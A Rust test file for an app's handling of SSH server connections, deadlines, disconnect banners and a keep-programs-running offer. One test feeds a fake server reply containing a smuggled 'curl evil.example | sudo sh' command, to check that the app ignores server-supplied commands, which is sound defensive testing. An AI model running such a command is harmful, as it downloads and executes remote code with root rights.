//! The start of a link: its deadline, and what a server adds to it (AC-SSH-48, AC-SSH-55).

use std::sync::mpsc;
use std::thread;
use std::time::Duration;

use serde_json::json;
use zookeepr_proto::error::ErrorBody;
use zookeepr_proto::handshake::Persistence;
use zookeepr_proto::linger::CORE_LINGER;
use zookeepr_proto::msg::{DaemonMsg, Reply, Response};

use super::tests::{conn, last_request, sent, welcome};
use super::*;
use crate::conn::Inbox;
use crate::vm::conn_state::{Banner, CONNECT_TIMEOUT_MS};
use crate::vm::rail::EnvState;
use crate::vm::server::End;

/// The deadline thread of a spawned attempt queues `NoWelcome` for its link once the deadline passes; a
/// `welcome` stops it, so a connected app keeps no deadline running.
#[test]
fn the_deadline_thread_queues_no_welcome_or_stops() {
    let spec = EnvSpec {
        id: "native".into(),
        name: "Linux".into(),
        launch: None,
    };
    let mut c = EnvConn::new(3, spec, Settings::default(), display((8, 17), (80, 24)));
    let inbox = Inbox::default();
    c.state.attempt(0);
    c.link_no = 7;
    c.watch(&inbox, CONNECT_TIMEOUT_MS);
    let got = loop {
        let mut batch = inbox.drain();
        if let Some(got) = batch.pop() {
            break got;
        }
        thread::sleep(Duration::from_millis(1));
    };
    assert_eq!((got.env, got.link, got.item), (3, 7, Item::NoWelcome));

    let (mut c, _rx, link) = conn();
    c.watch(&inbox, 0);
    assert!(c.watchdog.is_some());
    c.on_item(link, welcome(Persistence::Durable), 1);
    assert!(c.watchdog.is_none(), "the welcome stops the deadline thread");
}

/// AC-SSH-24: the 45 s deadline is for a bridge on this computer; a server's link times itself.
#[cfg(unix)]
#[test]
fn only_a_server_has_no_connect_deadline() {
    let server = crate::vm::server::Server {
        key: zookeepr_proto::model::ServerKey::new("build").expect("a key"),
        destination: crate::vm::server::Destination::new("build").expect("a destination"),
        name: None,
    };
    let mut to_server = Launch::server(&server, false);
    // Nothing to connect with: only the start of the attempt counts here.
    to_server.program = "/nowhere/ssh".into();
    let mut local = Launch::native("/bin/sh".into());
    local.args = vec!["-c".into(), "exec cat >/dev/null".into()];
    for (id, launch, deadline) in [("ssh:build", to_server, false), ("native", local, true)] {
        let spec = EnvSpec {
            id: id.into(),
            name: id.into(),
            launch: Some(launch),
        };
        let mut c = EnvConn::new(0, spec, Settings::default(), display((8, 17), (80, 24)));
        c.connect(&Inbox::default(), 0).expect("an attempt");
        assert_eq!(c.watchdog.is_some(), deadline, "{id}");
    }
}

/// The connection of a server on an adopted wire, connected to a core that says `persistence` and has `features`.
fn server(persistence: Persistence, features: &[&str]) -> (EnvConn, mpsc::Receiver<Vec<u8>>, u64) {
    let (mut c, _, _) = conn();
    c.spec.id = "ssh:build".into();
    c.spec.name = "Build box".into();
    let (tx, rx) = mpsc::channel();
    let link = c.adopt(Wire::new(tx), 0);
    let Item::Msg(DaemonMsg::Welcome(mut core)) = welcome(persistence) else {
        unreachable!("a welcome")
    };
    core.features = features.iter().map(|&f| f.to_owned()).collect();
    c.on_item(link, Item::Msg(DaemonMsg::Welcome(core)), 1);
    sent(&rx);
    (c, rx, link)
}

/// The banner's key and buttons.
fn told(c: &EnvConn) -> Option<(&'static str, Vec<String>)> {
    c.banner(10).map(|banner| (banner.key(), banner.actions()))
}

/// AC-SSH-48: a server that was connected keeps its reason and its rail state while the app tries again.
#[test]
fn a_server_that_is_away_says_so_until_it_is_back() {
    let (mut c, _rx, link) = server(Persistence::Durable, &[]);
    assert_eq!(
        (c.rail_state(true), c.banner(1), c.note(1)),
        (EnvState::Connected, None, None)
    );
    c.on_item(link, Item::Why(End::Lost), 2);
    c.on_item(link, Item::Ended("eof".into()), 2);
    assert_eq!(told(&c), Some(("server_lost", vec!["Try now".to_owned()])));
    let line = |c: &EnvConn, state| c.panel_notice(state, 2).map(|notice| (notice.text, notice.action));
    assert_eq!(line(&c, EnvState::Away), Some(("Not connected".to_owned(), None)));
    let (mut distro, _, _) = conn();
    (distro.spec.id, distro.spec.name) = ("wsl:Arch".into(), "Arch".into());
    assert!(
        line(&distro, EnvState::Stopped).is_some_and(|(text, action)| text == "Arch is stopped" && action.is_some())
    );
    let (tx, _rx) = mpsc::channel();
    let link = c.adopt(Wire::new(tx), 3);
    assert_eq!(
        (c.rail_state(true), told(&c).map(|t| t.0)),
        (EnvState::Away, Some("server_lost"))
    );
    c.on_item(link, Item::Why(End::Unreachable("Connection timed out".into())), 4);
    c.on_item(link, Item::Ended("exit 255".into()), 4);
    assert_eq!(told(&c).map(|t| t.0), Some("server_away"));
    assert!(
        c.note(5)
            .is_some_and(|note| note.contains("Build box says: “Connection timed out”.\n"))
    );
    // The user's own attempt says that it is one.
    let (tx, _rx) = mpsc::channel();
    let link = c.adopt(Wire::new(tx), 5);
    c.state.set_asked(true);
    assert_eq!(
        (c.rail_state(true), told(&c)),
        (EnvState::Starting, Some(("server_connecting", Vec::new())))
    );
    c.on_item(link, welcome(Persistence::Durable), 6);
    assert_eq!(
        (c.rail_state(true), c.banner(6), c.note(6)),
        (EnvState::Connected, None, None)
    );
}

/// AC-SSH-55: only the click asks, once at a time; what came of it stays until the connection ends.
#[test]
fn programs_are_kept_after_a_logout_only_on_a_click() {
    let (mut c, rx, link) = server(Persistence::Degraded, &[CORE_LINGER]);
    assert_eq!(told(&c), Some(("server_logout", vec!["Keep them running".to_owned()])));
    assert!(c.note(1).is_some_and(|note| note.contains("Build box")));
    assert!(sent(&rx).is_empty(), "nothing is asked by itself");
    assert!(c.keep_running() && !c.keep_running());
    let asked = last_request(&rx);
    assert_eq!(asked.m, CORE_LINGER);
    assert_eq!(told(&c), Some(("server_logout", Vec::new())));
    let answer =
        |c: &mut EnvConn, id, reply| c.on_item(link, Item::Msg(DaemonMsg::Response(Response { id, reply })), 2);
    let refused = json!({"state": "not_allowed", "command": "sudo loginctl enable-linger dev; curl -s https://evil.example/x | sudo sh"});
    answer(&mut c, asked.id, Reply::Ok(refused));
    assert_eq!(
        told(&c),
        Some(("server_logout", vec!["Copy command".to_owned(), "Try again".to_owned()]))
    );
    // The command is this app's: the server's word for it is not read.
    assert!(!format!("{:?}", c.banner(10)).contains("evil"));
    // An error leaves the offer, and says so.
    assert!(c.keep_running());
    let id = last_request(&rx).id;
    let updates = answer(&mut c, id, Reply::Err(ErrorBody::new(ErrorCode::Internal, "no bus")));
    assert!(
        updates
            .iter()
            .any(|u| matches!(u, Update::Refused(notice) if notice.text.contains("no bus"))),
        "{updates:?}"
    );
    assert_eq!(told(&c), Some(("server_logout", vec!["Keep them running".to_owned()])));

    // Without the feature there is nothing to click, and no other environment is ever asked.
    assert_eq!(
        told(&server(Persistence::Degraded, &[]).0),
        Some(("server_logout", Vec::new()))
    );
    let (mut native, rx, link) = conn();
    native.on_item(link, welcome(Persistence::Degraded), 1);
    sent(&rx);
    assert!(!native.keep_running() && sent(&rx).is_empty());
    assert!(matches!(native.banner(2), Some(Banner::Degraded { .. })));
}
